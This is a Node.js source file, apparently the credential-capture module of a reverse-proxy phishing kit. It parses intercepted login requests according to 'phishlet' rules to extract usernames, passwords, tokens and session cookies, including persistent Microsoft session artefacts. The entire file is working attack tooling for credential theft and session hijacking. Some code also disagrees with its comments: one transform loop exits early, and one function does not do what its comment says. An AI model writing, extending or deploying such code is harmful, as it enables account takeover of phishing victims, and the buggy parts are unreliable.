'use strict';

// Capture engine: typed extractors only.
//
//   body_form   application/x-www-form-urlencoded (and multipart, flattened)
//   body_json   dot path into a JSON object
//   header      response/request header by name
//   cookie      cookie by name (from the live jar)
//   url         query-string parameter
//
// No heuristic "scan the body for anything that looks like an email". Every
// rule names its source, so a rule that fires is explainable, and a rule that
// stops firing is a one-line YAML fix.

const { parseSetCookie } = require('../proxy/cookies');

function decodeComponent(s) {
  try {
    return decodeURIComponent(String(s).replace(/\+/g, ' '));
  } catch (err) {
    return String(s);
  }
}

function parseForm(body) {
  const out = new Map();
  if (typeof body !== 'string' || !body) return out;
  for (const pair of body.split('&')) {
    if (!pair) continue;
    const eq = pair.indexOf('=');
    const k = eq === -1 ? pair : pair.slice(0, eq);
    const v = eq === -1 ? '' : pair.slice(eq + 1);
    if (!k) continue;
    out.set(decodeComponent(k), decodeComponent(v));
  }
  return out;
}

// Multipart bodies are ambiguous without the boundary header, and re-parsing
// them byte-exactly is not worth the code: extract `name="x"` + the value blob
// that follows. Good enough for the two fields we care about (username,
// password) and never throws on an odd boundary.
function parseMultipart(body, contentType) {
  const out = new Map();
  if (typeof body !== 'string') return out;
  const m = /boundary=(?:"([^"]+)"|([^;]+))/i.exec(contentType || '');
  if (!m) return out;
  const boundary = m[1] || m[2].trim();
  const parts = body.split(`--${boundary}`);
  for (const part of parts) {
    const sep = part.indexOf('\r\n\r\n');
    const sep2 = sep === -1 ? part.indexOf('\n\n') : sep;
    if (sep2 === -1) continue;
    const head = part.slice(0, sep2);
    let value = part.slice(sep2 + (sep === -1 ? 2 : 4));
    value = value.replace(/\r?\n--?$/, '').replace(/\r?\n$/, '');
    const nameMatch = /name="([^"]+)"/i.exec(head);
    if (nameMatch) out.set(nameMatch[1], value);
  }
  return out;
}

function formFields(req) {
  const contentType = String(req.headers?.['content-type'] || '');
  if (/multipart\/form-data/i.test(contentType)) return parseMultipart(req.bodyText, contentType);
  return parseForm(req.bodyText);
}

function queryParam(url, key) {
  const q = url.indexOf('?');
  if (q === -1) return undefined;
  const params = new URLSearchParams(url.slice(q + 1));
  return params.has(key) ? params.get(key) : undefined;
}

function getDotPath(obj, dotted) {
  if (!dotted) return undefined;
  const parts = String(dotted).split('.');
  let cur = obj;
  for (const part of parts) {
    if (cur === null || cur === undefined) return undefined;
    if (Array.isArray(cur)) {
      const idx = Number(part);
      if (!Number.isInteger(idx)) return undefined;
      cur = cur[idx];
    } else if (typeof cur === 'object') {
      cur = cur[part];
    } else {
      return undefined;
    }
  }
  return cur;
}

function safeJson(text) {
  if (typeof text !== 'string') return null;
  const trimmed = text.trim();
  if (!trimmed) return null;
  if (trimmed[0] !== '{' && trimmed[0] !== '[') return null;
  try {
    return JSON.parse(trimmed);
  } catch (err) {
    return null;
  }
}

// ---------------------------------------------------------------- transforms

const TRANSFORMS = {
  trim: (v) => (typeof v === 'string' ? v.trim() : v),
  lower: (v) => (typeof v === 'string' ? v.toLowerCase() : v),
  urlencode: (v) => encodeURIComponent(String(v)),
  urldecode: (v) => decodeComponent(v),
  base64: (v) => Buffer.from(String(v), 'utf8').toString('base64'),
  json: (v) => {
    const parsed = safeJson(String(v));
    return parsed === null ? v : parsed;
  }
};

function applyTransforms(value, transforms) {
  let out = value;
  for (const t of transforms || []) {
    if (typeof t === 'string') {
      if (TRANSFORMS[t]) out = TRANSFORMS[t](out);
      continue;
    }
    if (t && t.type && TRANSFORMS[t.type]) out = TRANSFORMS[t.type](out);
    return out;
  }
  return out;
}

// ------------------------------------------------------------------ extractor

const KINDS = new Set(['body_form', 'body_json', 'header', 'cookie', 'url']);

// Kinds a rule may declare. `session` marks device/refresh artefacts that
// survive the login (PRT, ESTSAUTHPERSISTENT) as distinct from a one-off
// credential, so exports and the warning banner can treat them specially.
const CAPTURE_KINDS = new Set(['credential', 'token', 'cookie', 'meta', 'session', 'code']);

function extractOne(rule, req, jar) {
  const where = rule.where;
  if (!KINDS.has(where)) {
    return { ok: false, reason: `unknown where "${where}"` };
  }

  let value;
  if (where === 'body_form') {
    const fields = formFields(req);
    value = fields.get(rule.path);
  } else if (where === 'body_json') {
    const parsed = req.bodyJson !== undefined ? req.bodyJson : safeJson(req.bodyText);
    if (parsed === null || parsed === undefined) return { ok: false, reason: 'body is not JSON' };
    value = getDotPath(parsed, rule.path);
  } else if (where === 'header') {
    const headers = rule.session === 'response' ? (req.responseHeaders || {}) : (req.headers || {});
    value = headers[String(rule.path).toLowerCase()];
    if (Array.isArray(value)) value = value.join(', ');
  } else if (where === 'cookie') {
    const match = jar ? jar.snapshot().filter((c) => c.name === rule.path) : [];
    if (match.length === 0) return { ok: false, reason: `cookie ${rule.path} absent` };
    value = match[0].value;
  } else if (where === 'url') {
    value = queryParam(req.url || '', rule.path);
  }

  if (value === undefined || value === null) return { ok: false, reason: 'not present' };
  if (typeof value === 'object') value = JSON.stringify(value);

  const transformed = applyTransforms(value, rule.transform);
  if (transformed === undefined || transformed === null || transformed === '') {
    return { ok: false, reason: 'empty after transform' };
  }
  return { ok: true, value: transformed, where, key: rule.path };
}

// Regex rules: scan body for a named capture group. Provided for tokens that
// live inside JSON blobs whose nesting is unstable.
function extractRegex(rule, req) {
  if (!rule.regex) return { ok: false, reason: 'regex rule without a pattern' };
  let re;
  try {
    re = new RegExp(rule.regex, rule.regex_flags || 'i');
  } catch (err) {
    return { ok: false, reason: `bad regex: ${err.message}` };
  }
  const haystack = req.bodyText || '';
  const m = re.exec(haystack);
  if (!m) return { ok: false, reason: 'no match' };
  const value = m.groups && Object.keys(m.groups).length ? Object.values(m.groups)[0] : m[1];
  if (!value) return { ok: false, reason: 'match without a captured value' };
  return { ok: true, value: applyTransforms(value, rule.transform), where: 'regex', key: rule.name };
}

// Run a phishlet's capture rules against one request. Returns every hit, plus
// a record of misses so the UI can explain why a field did not land.
function runCapture(phishlet, req, jar) {
  const hits = [];
  const misses = [];
  for (const rule of phishlet.capture || []) {
    if (!rule || !rule.name) continue;
    const res = rule.regex && !rule.where ? extractRegex(rule, req) : extractOne(rule, req, jar);
    if (res.ok) {
      hits.push({
        name: rule.name,
        value: res.value,
        // `session: true` is the shorthand for "this is a session artefact";
        // an explicit `kind` always wins.
        kind: rule.kind || (rule.session === true ? 'session' : 'credential'),
        source: res.where,
        key: res.key,
        session: rule.session === true
      });
    } else {
      misses.push({ name: rule.name, where: rule.where || 'regex', reason: res.reason });
    }
  }
  return { hits, misses };
}

// Cookie captures are separate: they come from the jar snapshot, not the body,
// and they must all be stored together with the snapshot they came from.
function runCookieCapture(phishlet, jar) {
  const names = (phishlet.capture || [])
    .filter((r) => r && r.where === 'cookie')
    .map((r) => r.path);
  const wanted = new Set(names);
  return jar.snapshot().filter((c) => wanted.has(c.name));
}

// Decides whether a request is a credential-bearing step worth snapshotting.
// `auth_urls` are substring/regex matches from the phishlet; if none match we
// still accept a POST that produced at least one credential, because login
// endpoints move.
function isAuthRequest(phishlet, req) {
  const url = req.url || '';
  for (const pattern of phishlet.authUrls || []) {
    if (!pattern) continue;
    try {
      if (new RegExp(pattern, 'i').test(url)) return true;
    } catch (err) {
      if (url.includes(pattern)) return true;
    }
  }
  return false;
}

module.exports = {
  parseForm,
  parseMultipart,
  formFields,
  queryParam,
  getDotPath,
  safeJson,
  applyTransforms,
  TRANSFORMS,
  extractOne,
  extractRegex,
  runCapture,
  runCookieCapture,
  isAuthRequest,
  KINDS,
  CAPTURE_KINDS,
  parseSetCookie
};
